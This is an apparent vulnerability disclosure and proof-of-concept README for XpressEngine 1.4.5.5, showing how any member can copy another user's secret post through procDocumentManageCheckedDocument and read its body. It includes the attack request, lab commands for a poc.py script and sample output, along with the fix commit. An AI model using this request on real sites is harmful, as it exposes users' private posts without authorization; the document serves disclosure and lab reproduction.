# XE 1.4.x 글 일괄 복사 → 비밀글 본문 열람 (PoC)
|item|detail|
|--|--|
| Product | XpressEngine(XE) |
| Version | 1.4.5.5 (1.4.x, before the 1.4.5.10 merge) |
| Platform | PHP web application (OS independent) |
| Tested On | XE 1.4.5.5 + Board EX 0.9.3 (vulnerable), 1.5.0.8 (fixed), PHP 5.6.40, MySQL 5.5.62, Docker |
| Date | 2026-12-30 |
| Attack Vector | Network |

**아무 회원 계정**으로 관리자용 "선택한 글 복사"를 호출해 남의 비밀글을 복사하고,
복사본의 주인이 되어 본문을 열람 가능

| | 내용 | 영향 버전 | 수정 |
|---|---|---|---|
| 일괄 복사 | `procDocumentManageCheckedDocument`가 로그인 여부만 확인하고, 글마다 주인·관리자인지 확인하지 않음 | 1.4.5.5에서 확인 | [`a0d57a3`](https://github.com/xpressengine/xe-core/commit/a0d57a320fc0b21a5f2241d76dfcf90c419a45f4) (2011-09-22, "merge with 1.4.5 branch(1.4.5.10)"), 1.5.0 이후 전부 포함 |


## 원리

```
POST /index.php
module=document&act=procDocumentManageCheckedDocument&type=copy&cart=<글 번호>&target_module=<게시판 module_srl>
```

1. [이 액션은 모듈 설정에 "회원이면 실행 가능"으로 등록](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/conf/module.xml#L11)
2. [함수 안에서도 로그인 여부만 확인](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.controller.php#L1567-L1568)
3. [`type=copy`면 `cart`의 글을 `target_module`로 복사](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.controller.php#L1619-L1622)
4. [복사는 원본 글의 내용을 통째로 읽어 새 글로 등록. 요청자가 그 글을 읽을 수 있는지는 확인하지 않음](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.admin.controller.php#L181-L220)
5. [글을 등록한 세션에는 그 글의 권한이 부여](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.controller.php#L254) ([`addGrant`](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.controller.php#L135-L137))
6. [`isGranted()`는 그 세션 값이 있으면 true](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.item.php#L65-L66)이므로, [복사본이 비밀글이어도 본문이 출력](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.item.php#L259)

[수정된 버전](https://github.com/xpressengine/xe-core/blob/22591f44b0a27a8e7a9a895e398ac78b822fb6ce/modules/document/document.controller.php#L1597-L1603)은 `cart`의 글마다 `isGranted()`를 확인

같은 함수의 `type=move`, `type=delete`, `type=trash`도 1.4.5.5에서는 같은 확인만 거침.

| 버전 | 결과 |
|---|---|
| 1.4.5.5 (+ Board EX 0.9.3) | 복사본 생성, 본문 열람 |
| 1.5.0.8 | "You do not have permission to access." |

## PoC

```bash
docker compose up --build -d
docker compose logs | grep "lab:" # wait until both lines show "XE installed"

# 1.4.5.5 + Board EX (log in with the user id)
python3 poc.py http://127.0.0.1:8221 --document-srl 900001 --board-srl 900000 --user attacker --password attacker-password
# 1.5.0.8 (log in with the email address) -> refused
python3 poc.py http://127.0.0.1:8222 --document-srl 900001 --board-srl 63 --user attacker@example.com --password attacker-password

docker compose down -v
```

Example output (1.4.5.5):

```
[+] Logged in as attacker
[*] Original 900001 opened directly: the body is hidden
[+] A copy was created: post 59
[+] Body of the copy:
    LAB-SECRET-BODY: the refund account is 000-0000-0000.
```

Example output (1.5.0.8):

```
[+] Logged in as attacker@example.com
[*] Original 900001 opened directly: the body is hidden
[-] Not copied: You do not have permission to access.
```

The PoC leaves one copied post on the board. The lab has a secret post 900001 written by the member `victim` and a member `attacker` with no special rights. All of it is made-up data.

The 1.4.x core has no board module (it joined the core in 2014), so the 1.4.5.5 lab adds the third-party board Board EX 0.9.3. The vulnerable code is the core document module; the board is only used to read the copy.

## Warning

Use this only against reproduction environments you have set up yourself or targets you have explicit authorization to test. Using it on someone else's system without permission is illegal.